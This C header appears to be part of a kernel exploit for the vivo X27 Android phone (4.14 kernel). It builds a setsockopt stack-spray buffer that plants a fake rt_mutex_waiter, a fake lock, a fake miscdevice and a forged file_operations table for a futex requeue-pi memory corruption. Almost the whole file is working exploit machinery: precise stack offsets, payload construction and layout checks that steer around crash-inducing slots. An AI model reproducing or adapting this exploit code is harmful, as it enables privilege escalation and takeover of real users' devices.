/* g3_layout_x27.h — vivo X27 (PD1838 / SM6150 / 4.14.117-perf+) G3 window
 *
 * Geometry (static disassembly, see docs/reference/device-x27.md §1.1):
 *   E      = stack_base + 0x3EC0        (vectors+0x408: sub sp,sp,#0x140)
 *   IPv4 MCAST_JOIN_SOURCE_GROUP(46) 0x108-byte copy:
 *     SyS_setsockopt 0x50 -> sock_common_setsockopt 0x10 -> udp_setsockopt 0x10
 *     -> ip_setsockopt 0x30 -> do_ip_setsockopt 0x190, buf at do_ip sp+0x20
 *     W = E - 0x210 = stack_base + 0x3CB0, size 0x108
 *   futex requeue-pi waiter (inlined in do_futex):
 *     SyS_futex 0x70 -> do_futex 0x1F0, rt_mutex_waiter at do_futex sp+0xD0
 *     waiter = E - 0x190 = W + 0x80, domain [0x80, 0xD0)
 *
 * Why the Y7s layout cannot be reused:
 *   Y7s  : waiter = W+0x90, fake_lock=W+0x00, F=W+0x20, T=W+0x40
 *          T overlaps waiter at T+0x50..T+0x98: fops.compat_ioctl(0x90)=waiter.parent,
 *          fops.mmap(0x98)=waiter.rb_right, open/flush/release/fsync land on zero slots.
 *   X27  : waiter = W+0x80 (0x10 earlier). With T=0x40 the overlap becomes
 *          poll(0x80), unlocked_ioctl(0x88), release(0x70<-0xB0? see below)...
 *          -> open()/close() or the ioctl HIT discriminator would hit waiter pointers.
 *
 * X27 layout A (this file): T starts at 0x08, sharing the table with fake_lock
 * and F; this keeps every user-reachable fops slot safe:
 *
 *   abs  fops slot         source field                value
 *   0x08 owner             fake_lock.waiters.rb_root    0
 *   0x10 llseek            fake_lock.rb_leftmost        waiter  (POISON: never lseek)
 *   0x18 read              fake_lock.owner              0       -> read() = -EINVAL
 *   0x20 write             F.minor + hi                minor   (POISON: never write)
 *   0x28 read_iter         F.name                      0
 *   0x30 write_iter        F.fops                      T       (POISON: never write)
 *   0x38 iterate           F.list.next                 pc=A-8  (POISON: never getdents)
 *   0x40 iterate_shared    F.list.prev                 0
 *   0x48 poll              0                           0
 *   0x50 unlocked_ioctl    0                           0       -> ioctl() = -ENOTTY (HIT)
 *   0x58 compat_ioctl      0                           0
 *   0x60 mmap              0                           0       (safe by accident)
 *   0x68 open              0                           0
 *   0x70 flush             0                           0
 *   0x78 release           0                           0
 *   0x80 fsync             waiter.tree.parent_color    pc      (POISON: never fsync)
 *   0x88 fasync            waiter.tree.rb_right        R=W+0x38 (only if FASYNC flag)
 *   0x90 lock              waiter.tree.rb_left        0
 *   0x98 sendpage          waiter.pi_tree.parent      0
 *   0xA0 get_unmapped_area waiter.pi_tree.rb_right    0
 *   0xA8 check_flags       waiter.pi_tree.rb_left     0
 *   (T spans [0x08, 0xB0) — waiter.lock @0xB8 / prio @0xC0 are OUTSIDE the fops table)
 *
 * IPv4 family checks (do_ip_setsockopt, after the copy):
 *   ldrh [sp+0x28] == AF_INET(2)?  sp+0x20=W -> W+0x08 low16 == 0   -> mismatch, -EADDRNOTAVAIL
 *   ldrh [sp+0xA8] == AF_INET(2)?  -> W+0x88 low16 == low16(R)     -> mismatch (0x3CE8 on a 16K-aligned stack)
 * Both fail -> the syscall returns -EADDRNOTAVAIL right after the copy, never walking mc lists.
 */
#ifndef G3_LAYOUT_X27_H
#define G3_LAYOUT_X27_H

#include <stdint.h>

#define G3_S_FRAME_SIZE     0x140u
#define G3_THREAD_SIZE      0x4000u
#define G3_E_INPAGE         0x3EC0u
#define G3_W_DEPTH          0x210u
#define G3_W_INPAGE         0x3CB0u
#define G3_W_SIZE           0x108u

/* windows / structures (W-relative) */
#define G3_FAKELOCK_OFF     0x00u
#define G3_FAKELOCK_END     0x20u
#define G3_F_OFF            0x20u
#define G3_R_OFF            0x38u   /* F + 0x18 */
#define G3_T_OFF            0x08u   /* X27: shared with fake_lock/F */
#define G3_T_SPAN           0xA8u
#define G3_WAITER_OFF       0x80u
#define G3_WAITER_END       0xD0u
#define G3_SCRATCH_MAGIC_OFF 0xE8u
#define G3_SCRATCH_SELF_OFF  0xF0u

/* miscdevice / fops field offsets (device-verified in target_x27.h) */
#define G3_MISCDEV_MINOR    0x00u
#define G3_MISCDEV_FOPS     0x10u
#define G3_MISCDEV_LIST     0x18u
#define G3_FOPS_OWNER       0x00u
#define G3_FOPS_LLSEEK      0x08u
#define G3_FOPS_READ        0x10u
#define G3_FOPS_WRITE       0x18u
#define G3_FOPS_READ_ITER   0x20u
#define G3_FOPS_WRITE_ITER  0x28u
#define G3_FOPS_ITERATE     0x30u
#define G3_FOPS_ITERATE_SH  0x38u
#define G3_FOPS_POLL        0x40u
#define G3_FOPS_UNLOCKED_IOCTL 0x48u
#define G3_FOPS_COMPAT_IOCTL 0x50u
#define G3_FOPS_MMAP        0x58u
#define G3_FOPS_OPEN        0x60u
#define G3_FOPS_FLUSH       0x68u
#define G3_FOPS_RELEASE     0x70u
#define G3_FOPS_FSYNC       0x78u
#define G3_FOPS_FASYNC      0x80u
#define G3_FOPS_LOCK        0x88u
#define G3_FOPS_SENDPAGE    0x90u
#define G3_FOPS_GET_UNMAPPED 0x98u
#define G3_FOPS_CHECK_FLAGS 0xA0u

typedef enum {
    G3K_ZERO = 0, G3K_FAKELOCK, G3K_WAITER, G3K_F, G3K_T, G3K_R, G3K_PC,
    G3K_PRIO, G3K_MINOR, G3K_MINOR_HI, G3K_MAGIC, G3K_SELF
} g3_kind;

struct g3_slot {
    uint16_t off;
    uint8_t  width;
    uint8_t  kind;
    const char *field;
    const char *note;
};

static const struct g3_slot g3_slots[] = {
    { 0x00, 8, G3K_ZERO,      "fake_lock.wait_lock",        "" },
    { 0x08, 8, G3K_ZERO,      "fake_lock.waiters.rb_root / fops.owner / family1", "lo16=0 != AF_INET" },
    { 0x10, 8, G3K_WAITER,    "fake_lock.rb_leftmost / fops.llseek", "POISON: never lseek" },
    { 0x18, 8, G3K_ZERO,      "fake_lock.owner / fops.read", "read() -> -EINVAL" },
    { 0x20, 4, G3K_MINOR,     "F.minor / fops.write(lo)",    "POISON: never write" },
    { 0x24, 4, G3K_MINOR_HI,  "F.minor hi",                  "" },
    { 0x28, 8, G3K_ZERO,      "F.name / fops.read_iter",     "" },
    { 0x30, 8, G3K_T,         "F.fops / fops.write_iter",    "POISON: never write" },
    { 0x38, 8, G3K_PC,        "F.list.next / fops.iterate",  "POISON: never getdents" },
    { 0x40, 8, G3K_ZERO,      "F.list.prev / fops.iterate_shared", "" },
    { 0x48, 8, G3K_ZERO,      "fops.poll",                   "" },
    { 0x50, 8, G3K_ZERO,      "fops.unlocked_ioctl",         "ioctl() -> -ENOTTY: HIT discriminator" },
    { 0x58, 8, G3K_ZERO,      "fops.compat_ioctl",           "" },
    { 0x60, 8, G3K_ZERO,      "fops.mmap",                   "safe: 0" },
    { 0x68, 8, G3K_ZERO,      "fops.open",                   "" },
    { 0x70, 8, G3K_ZERO,      "fops.flush",                  "" },
    { 0x78, 8, G3K_ZERO,      "fops.release",                "" },
    { 0x80, 8, G3K_PC,        "waiter.tree.parent_color / fops.fsync", "== A-8; POISON: never fsync" },
    { 0x88, 8, G3K_R,         "waiter.tree.rb_right / fops.fasync / family2", "lo16 != AF_INET; only if FASYNC" },
    { 0x90, 8, G3K_ZERO,      "waiter.tree.rb_left / fops.lock", "" },
    { 0x98, 8, G3K_ZERO,      "waiter.pi_tree.parent_color / fops.sendpage", "" },
    { 0xA0, 8, G3K_ZERO,      "waiter.pi_tree.rb_right / fops.get_unmapped_area", "" },
    { 0xA8, 8, G3K_ZERO,      "waiter.pi_tree.rb_left / fops.check_flags", "" },
    { 0xB0, 8, G3K_ZERO,      "waiter.task",                 "" },
    { 0xB8, 8, G3K_FAKELOCK,  "waiter.lock",                 "top_waiter BUG_ON(w->lock != lock)" },
    { 0xC0, 4, G3K_PRIO,      "waiter.prio",                 "130 != 120 => chain erases" },
    { 0xC4, 4, G3K_ZERO,      "(prio pad)",                  "" },
    { 0xC8, 8, G3K_ZERO,      "waiter.deadline/pad",         "" },
    { 0xD0, 8, G3K_ZERO,      "(tail)",                      "" },
    { 0xD8, 8, G3K_ZERO,      "(tail)",                      "" },
    { 0xE0, 8, G3K_ZERO,      "(tail)",                      "" },
    { 0xE8, 8, G3K_MAGIC,     "scratch.magic",               "forensic" },
    { 0xF0, 8, G3K_SELF,      "scratch.self",                "forensic" },
    { 0xF8, 8, G3K_ZERO,      "(tail)",                      "" },
    { 0x100, 8, G3K_ZERO,     "(tail)",                      "" },
};
#define G3_NSLOTS ((int)(sizeof(g3_slots) / sizeof(g3_slots[0])))

#define G3_MAGIC        0x323758335F523347ULL /* "X27X_R3G" */
#define G3_STAMP_PRIO   130

struct g3_geo {
    uint64_t stack_base, E, W, A, pc, fake_lock, waiter, F, R, T;
    uint32_t minor;
};

static inline void g3_geo_from_base(struct g3_geo *g, uint64_t base, uint64_t misc_list, uint32_t minor)
{
    g->stack_base = base;
    g->E = base + G3_E_INPAGE;
    g->W = g->E - G3_W_DEPTH;
    g->A = misc_list;
    g->pc = misc_list - 8;
    g->fake_lock = g->W + G3_FAKELOCK_OFF;
    g->waiter = g->W + G3_WAITER_OFF;
    g->F = g->W + G3_F_OFF;
    g->R = g->W + G3_R_OFF;
    g->T = g->W + G3_T_OFF;
    g->minor = minor;
}

static inline uint64_t g3_slot_value(const struct g3_geo *g, const struct g3_slot *s)
{
    switch (s->kind) {
    case G3K_ZERO: return 0;
    case G3K_FAKELOCK: return g->fake_lock;
    case G3K_WAITER: return g->waiter;
    case G3K_F: return g->F;
    case G3K_T: return g->T;
    case G3K_R: return g->R;
    case G3K_PC: return g->pc;
    case G3K_PRIO: return G3_STAMP_PRIO;
    case G3K_MINOR: return g->minor & 0xFFFFFFFFULL;
    case G3K_MINOR_HI: return 0xFFFFFFFFULL;
    case G3K_MAGIC: return G3_MAGIC;
    case G3K_SELF: return g->W;
    default: return 0;
    }
}

static inline void g3_build(const struct g3_geo *g, unsigned char *buf)
{
    int i; unsigned b;
    for (i = 0; i < G3_NSLOTS; i++) {
        const struct g3_slot *s = &g3_slots[i];
        uint64_t v = g3_slot_value(g, s);
        for (b = 0; b < s->width; b++) buf[s->off + b] = (unsigned char)(v >> (8 * b));
    }
}

static inline uint64_t g3_ld64(const unsigned char *p)
{
    uint64_t v = 0; unsigned b;
    for (b = 0; b < 8; b++) v |= (uint64_t)p[b] << (8 * b);
    return v;
}
static inline uint32_t g3_ld32(const unsigned char *p)
{
    uint32_t v = 0; unsigned b;
    for (b = 0; b < 4; b++) v |= (uint32_t)p[b] << (8 * b);
    return v;
}

/* ---- S1 canary payload (no kernel pointers, reject-by-construction) ----
 * Pattern qword i = 0xAAAA000000000000 | i, then the two family slots
 * (W+0x08 / W+0x88 low16) are forced to 0x1111 / 0x2222 so do_ip_setsockopt
 * takes the -EADDRNOTAVAIL branch (never AF_INET=2) by construction.
 * The 0xAAAA top-16 marker prefix survives the overrides and is what the
 * checker below uses to assert "no kernel pointer in the canary buffer". */
static inline void g3_build_canary(unsigned char *buf)
{
    unsigned off, b;
    for (off = 0; off + 8 <= G3_W_SIZE; off += 8) {
        uint64_t m = 0xAAAA000000000000ULL | (uint64_t)(off >> 3);
        for (b = 0; b < 8; b++) buf[off + b] = (unsigned char)(m >> (8 * b));
    }
    buf[0x08] = 0x11; buf[0x09] = 0x11;   /* family slot 1 != AF_INET */
    buf[0x88] = 0x22; buf[0x89] = 0x22;   /* family slot 2 != AF_INET */
}

static inline int g3_canary_check(const unsigned char *buf, const char **why)
{
    unsigned off;
    if ((g3_ld32(buf + 0x08) & 0xFFFFu) == 2u) { *why = "canary family@0x08 == AF_INET"; return -1; }
    if ((g3_ld32(buf + 0x88) & 0xFFFFu) == 2u) { *why = "canary family@0x88 == AF_INET"; return -1; }
    for (off = 0; off + 8 <= G3_W_SIZE; off += 8) {
        if ((g3_ld64(buf + off) >> 48) != 0xAAAAULL) { *why = "canary qword lost 0xAAAA marker prefix"; return -1; }
    }
    return 0;
}

static inline const char *g3_reach(const unsigned char *buf, int fop_off)
{
    return g3_ld64(buf + G3_T_OFF + fop_off) ? "nonzero" : "zero";
}

static inline int g3_verify(const struct g3_geo *g, const unsigned char *buf, const char **why)
{
    int i;
    if (g->stack_base & 0x3FFFULL) { *why = "stack_base not 16KiB aligned"; return -1; }
    if ((g->W & 0x3FFFULL) != G3_W_INPAGE) { *why = "W in-page != 0x3cb0"; return -1; }
    if (g->E - g->W != G3_W_DEPTH) { *why = "E - W != 0x210"; return -1; }
    if (g->waiter != g->W + G3_WAITER_OFF) { *why = "waiter != W + 0x80"; return -1; }
    if (g->R != g->F + G3_MISCDEV_LIST) { *why = "R != F + 0x18"; return -1; }
    if (g->T != g->W + G3_T_OFF) { *why = "T != W + 0x08"; return -1; }
    if (g->T + G3_T_SPAN > g->W + G3_W_SIZE) { *why = "fops table leaves the window"; return -1; }
    if (g->waiter + G3_WAITER_END - G3_WAITER_OFF > g->W + G3_W_SIZE) { *why = "waiter leaves the window"; return -1; }
    if (g->F < g->W + G3_FAKELOCK_END || g->F + 0x20 > g->waiter) { *why = "F outside [0x20,0x60]"; return -1; }
    if (g->T + G3_FOPS_RELEASE + 8 > g->W + G3_W_SIZE) { *why = "release slot outside window"; return -1; }

    for (i = 0; i < G3_NSLOTS; i++) {
        const struct g3_slot *s = &g3_slots[i];
        if ((uint32_t)s->off + s->width > G3_W_SIZE) { *why = "slot outside 264B"; return -1; }
        if (s->width != 4 && s->width != 8) { *why = "bad width"; return -1; }
        if (i && g3_slots[i - 1].off + g3_slots[i - 1].width != s->off) { *why = "slots not contiguous"; return -1; }
    }
    if (buf) {
        for (i = 0; i < G3_NSLOTS; i++) {
            const struct g3_slot *s = &g3_slots[i];
            uint64_t v = 0; unsigned b;
            for (b = 0; b < s->width; b++) v |= (uint64_t)buf[s->off + b] << (8 * b);
            if (v != g3_slot_value(g, s)) { *why = "buffer != table"; return -1; }
        }
        /* IPv4 do_ip_setsockopt family checks: must NOT equal AF_INET(2) -> -EADDRNOTAVAIL */
        if ((g3_ld32(buf + 0x08) & 0xFFFF) == 2) { *why = "W+0x08 lo16 == AF_INET"; return -1; }
        if ((g3_ld32(buf + 0x88) & 0xFFFF) == 2) { *why = "W+0x88 lo16 == AF_INET"; return -1; }
        /* fake lock */
        if (g3_ld64(buf + 0x00) != 0) { *why = "wait_lock != 0"; return -1; }
        if (g3_ld64(buf + 0x08) != 0) { *why = "waiters.rb_root != 0"; return -1; }
        if (g3_ld64(buf + 0x10) != g->waiter) { *why = "rb_leftmost != waiter"; return -1; }
        if (g3_ld64(buf + 0x18) != 0) { *why = "fake_lock.owner != 0"; return -1; }
        /* miscdevice F */
        if (g3_ld32(buf + 0x20) != g->minor) { *why = "F.minor mismatch"; return -1; }
        if (g3_ld64(buf + 0x30) != g->T) { *why = "F.fops != T"; return -1; }
        /* waiter domain: only documented non-zero fields */
        if (g3_ld64(buf + 0x80) != g->pc) { *why = "W+0x80 != pc"; return -1; }
        if (g3_ld64(buf + 0x88) != g->R) { *why = "W+0x88 != R"; return -1; }
        if (g3_ld64(buf + 0x90) != 0) { *why = "W+0x90 != 0"; return -1; }
        if (g3_ld64(buf + 0x98) != 0 || g3_ld64(buf + 0xA0) != 0 || g3_ld64(buf + 0xA8) != 0) { *why = "pi_tree != 0"; return -1; }
        if (g3_ld64(buf + 0xB0) != 0) { *why = "waiter.task != 0"; return -1; }
        if (g3_ld64(buf + 0xB8) != g->fake_lock) { *why = "waiter.lock != fake_lock"; return -1; }
        if (g3_ld32(buf + 0xC0) != (uint32_t)G3_STAMP_PRIO) { *why = "waiter.prio != 130"; return -1; }
        /* user-reachable fops slots: open/flush/release/owner/mmap/poll must be zero */
        if (g3_ld64(buf + G3_T_OFF + G3_FOPS_OWNER) != 0) { *why = "fops.owner != 0"; return -1; }
        if (g3_ld64(buf + G3_T_OFF + G3_FOPS_OPEN) != 0) { *why = "fops.open != 0"; return -1; }
        if (g3_ld64(buf + G3_T_OFF + G3_FOPS_FLUSH) != 0) { *why = "fops.flush != 0"; return -1; }
        if (g3_ld64(buf + G3_T_OFF + G3_FOPS_RELEASE) != 0) { *why = "fops.release != 0"; return -1; }
        if (g3_ld64(buf + G3_T_OFF + G3_FOPS_MMAP) != 0) { *why = "fops.mmap != 0"; return -1; }
        if (g3_ld64(buf + G3_T_OFF + G3_FOPS_POLL) != 0) { *why = "fops.poll != 0"; return -1; }
        /* read() must end in -EINVAL: read==0 and read_iter==0 */
        if (g3_ld64(buf + G3_T_OFF + G3_FOPS_READ) != 0) { *why = "fops.read != 0"; return -1; }
        if (g3_ld64(buf + G3_T_OFF + G3_FOPS_READ_ITER) != 0) { *why = "fops.read_iter != 0"; return -1; }
        /* HIT discriminator: ioctl must end in -ENOTTY */
        if (g3_ld64(buf + G3_T_OFF + G3_FOPS_UNLOCKED_IOCTL) != 0) { *why = "fops.unlocked_ioctl != 0"; return -1; }
    }
    return 0;
}

#endif /* G3_LAYOUT_X27_H */
